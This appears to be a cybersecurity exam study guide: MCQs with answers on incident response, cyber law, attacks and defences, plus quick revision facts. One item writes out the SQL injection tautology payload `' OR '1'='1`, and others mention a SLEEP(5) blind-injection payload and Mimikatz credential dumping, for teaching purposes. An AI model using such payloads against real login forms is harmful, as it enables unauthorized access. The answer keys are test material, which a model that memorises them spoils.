### Incident Response & Management

**Q91.** (Scenario-Based) A security analyst detects that a server is currently communicating with a known malicious Command and Control (C&C) IP address. The analyst immediately disconnects the server from the network. Which phase of the PICERL framework is this?

- A) Identification
- B) Containment
- C) Eradication
- D) Recovery

**Answer: B) Containment**

**Q92.** (Conceptual) During which phase of the Incident Response process is the "Root Cause Analysis" performed to ensure the vulnerability is fully patched before the system goes back online?

- A) Preparation
- B) Identification
- C) Eradication
- D) Recovery

**Answer: C) Eradication**

**Q93.** (Code/Logic) A CSIRT team is reviewing the following "Post-Mortem" log entry. Which phase of the IR lifecycle does this activity represent? ir-meeting-notes.txt [REPORT] - The attacker used a SQL injection in the login form. - Action: Implement WAF rules and parameterized queries. - Result: Updated developer training manual for next year.

- A) Preparation
- B) Containment
- C) Recovery
- D) Lessons Learned

**Answer: D) Lessons Learned**

**Q94.** (Conceptual) What is the primary goal of the Recovery phase in incident management?

- A) To catch the hacker and put them in jail.
- B) To restore affected systems to their normal operational state and verify that they are functioning correctly without any remaining threats.
- C) To buy new hardware for the office.
- D) To hide the incident from the public.

**Answer: B) To restore affected systems to their normal operational state and verify that they are functioning correctly without any remaining threats.**

**Q95.** (Conceptual) In the context of the Identification phase, what is an Indicator of Compromise (IoC)?

- A) A tool used to encrypt a hard drive.
- B) A certificate issued by a trusted authority.
- C) A piece of forensic evidence (such as a specific file hash, IP address, or registry key) that indicates a high probability of a system breach.
- D) A backup of the system configuration.

**Answer: C) A piece of forensic evidence (such as a specific file hash, IP address, or registry key) that indicates a high probability of a system breach.**


### Cyber Laws & Ethics

**Q96.** (Scenario-Based) A user in the European Union requests that a social media company delete all their photos, posts, and personal profile data because they no longer wish to use the service. Under GDPR, which principle is the user exercising?

- A) Right to Data Portability
- B) Right of Access
- C) Right to Erasure (Right to be Forgotten)
- D) Right to Rectification

**Answer: C) Right to Erasure (Right to be Forgotten)**

**Q97.** (Conceptual) Which form of Intellectual Property is most commonly used to protect the actual source code of a software application from being copied by a competitor?

- A) Copyright
- B) Patent
- C) Trademark
- D) Service Mark

**Answer: A) Copyright**

**Q98.** (Scenario-Based) A security researcher finds a critical vulnerability in a large bank's website. Instead of selling it on the dark web, they document it and send a private report to the bank's security team, giving them 90 days to fix it. This is known as:

- A) Full Disclosure
- B) Responsible (Coordinated) Disclosure
- C) Cyber Espionage
- D) Intellectual Theft

**Answer: B) Responsible (Coordinated) Disclosure**

**Q99.** (Conceptual) What is the main legal issue addressed by the Computer Fraud and Abuse Act (CFAA)?

- A) Software licensing fees.
- B) Accessing a computer or network "without authorization" or "exceeding authorized access."
- C) The speed of the internet connection.
- D) The use of open-source libraries.

**Answer: B) Accessing a computer or network "without authorization" or "exceeding authorized access."**

**Q100.** (Comparison) What is the difference between Proprietary and GPL (General Public License) software?

- A) GPL software is always free of cost.
- B) Proprietary software restricts the user's right to view or modify the source code; GPL requires that any modifications also be released under the same open-source terms.
- C) Proprietary software is only for Windows.
- D) GPL software is less secure.

**Answer: B) Proprietary software restricts the user's right to view or modify the source code; GPL requires that any modifications also be released under the same open-source terms.**


---

## Extra 30 MCQs from the course lectures (answers at the end)

1. ARPANET was created in: (a) 1959 (b) 1969 (c) 1979 (d) 1989
2. The first website, info.cern.ch, was launched by: (a) Ray Tomlinson (b) Bob Thomas (c) Tim Berners-Lee (d) Fred Cohen
3. Which is NOT one of the five core principles in Lecture 4? (a) Authenticity (b) Accountability (c) Anonymity (d) Availability
4. "High reward, low risk" describes: (a) physical theft (b) cyber fraud (c) espionage only (d) piracy only
5. Spreading rumours online to damage someone's reputation: (a) flaming (b) denigration (c) exclusion (d) outing
6. Installing one licensed copy on many office PCs: (a) counterfeiting (b) hard-disk loading (c) softlifting (d) keygen
7. Reaper is known as: (a) the first worm (b) the first antivirus (c) the first ransomware (d) the first rootkit
8. Switches and MAC addresses work at OSI layer: (a) 1 (b) 2 (c) 3 (d) 4
9. Port scanning and session hijacking are listed as threats at OSI layer: (a) 2 (b) 3 (c) 4 (d) 7
10. Nmap NULL scan sets: (a) SYN (b) FIN (c) no flags (d) FIN, PSH, URG
11. A closed port answering a FIN scan sends: (a) SYN-ACK (b) RST (c) nothing (d) ICMP echo
12. Most stealthy scan in the lecture's table: (a) TCP connect (b) SYN (c) UDP (d) FIN/NULL/Xmas
13. SSL stripping downgrades: (a) TCP to UDP (b) HTTPS to HTTP (c) IPv6 to IPv4 (d) WPA3 to WPA2
14. `' OR '1'='1` is an example of: (a) time-based blind SQLi (b) tautology / authentication bypass (c) XSS (d) CSRF
15. `SLEEP(5)` in a payload indicates: (a) union-based (b) error-based (c) time-based blind (d) out-of-band
16. Accessing another customer's account by changing ?user_id=101 to 102 is: (a) vertical escalation (b) horizontal escalation (c) kernel exploit (d) DoS
17. Mimikatz is mainly used for: (a) port scanning (b) credential dumping (c) packet capture (d) disk imaging
18. Dirty COW is a: (a) Windows token tool (b) Linux kernel privilege-escalation bug (c) phishing kit (d) firewall
19. An employee who clicks phishing links out of carelessness is a: (a) malicious insider (b) negligent insider (c) third-party insider (d) hacktivist
20. Security testing that analyses source code without running it: (a) DAST (b) SAST (c) IAST (d) pentest
21. Endpoint tool that is behaviour-based with real-time response: (a) signature AV (b) EDR (c) MDM (d) LDAP
22. SAML and OpenID Connect are used for: (a) disk encryption (b) SSO / federation (c) packet filtering (d) backups
23. Feature where each boot component verifies the next: (a) sandboxing (b) secure boot (c) tokenization (d) DLP
24. Replacing card numbers with random values in payment systems: (a) masking (b) hashing (c) tokenization (d) salting
25. Backup that copies everything changed since the last **full** backup: (a) incremental (b) differential (c) full (d) mirror
26. Firewall working at Layers 3 to 7 with DPI and IPS: (a) packet filter (b) stateful (c) NGFW (d) circuit-level
27. Behavioural biometric: (a) iris (b) fingerprint (c) gait (d) DNA
28. Lock an account after several failed logins mainly stops: (a) rainbow tables (b) brute force (c) shoulder surfing (d) keylogging
29. Main weakness of a password manager: (a) no encryption (b) single point of failure (master password) (c) cannot generate passwords (d) only works offline
30. Three principles of access control policy in Lecture 20: (a) CIA (b) least privilege, need-to-know, separation of duties (c) AAA (d) PDCA

**Answers:** 1 b, 2 c, 3 c, 4 b, 5 b, 6 c, 7 b, 8 b, 9 c, 10 c, 11 b, 12 d, 13 b, 14 b, 15 c, 16 b, 17 b, 18 b, 19 b, 20 b, 21 b, 22 b, 23 b, 24 c, 25 b, 26 c, 27 c, 28 b, 29 b, 30 b.

## Fast facts for the morning of the viva
- Virus = host + user action; worm = self-spreading; Trojan = disguised, no replication; rootkit = hidden admin access; ransomware = encrypts for ransom; spyware/keylogger = steals data.
- Symmetric = one key (AES, DES); asymmetric = key pair (RSA, ECC); hash = one-way (SHA-256; MD5 and SHA-1 broken).
- Sign with **sender's private key**, verify with **sender's public key**. Encrypt for confidentiality with **receiver's public key**.
- Digital signature gives integrity + authentication + **non-repudiation**.
- Salt defeats rainbow tables. MFA defeats most stolen-password attacks.
- IDS alerts, IPS blocks (inline). Signature detection misses zero-days; anomaly/heuristic catches them.
- DMZ hosts public servers (web, mail, DNS). WAF blocks SQLi/XSS at Layer 7.
- RBAC = roles; MAC = labels, central; DAC = owner decides.
- Ports: 21 FTP, 22 SSH, 23 Telnet, 25 SMTP, 53 DNS, 80 HTTP, 110 POP3, 143 IMAP, 161/162 SNMP, 443 HTTPS, 445 SMB, 502 Modbus, 3389 RDP.
- Laws: PECA 2016 (Pakistan), ETO 2002 (e-signatures), Budapest Convention 2001 (international), CFAA 1986 (US), Computer Misuse Act 1990 (UK), GDPR 2018 (EU).
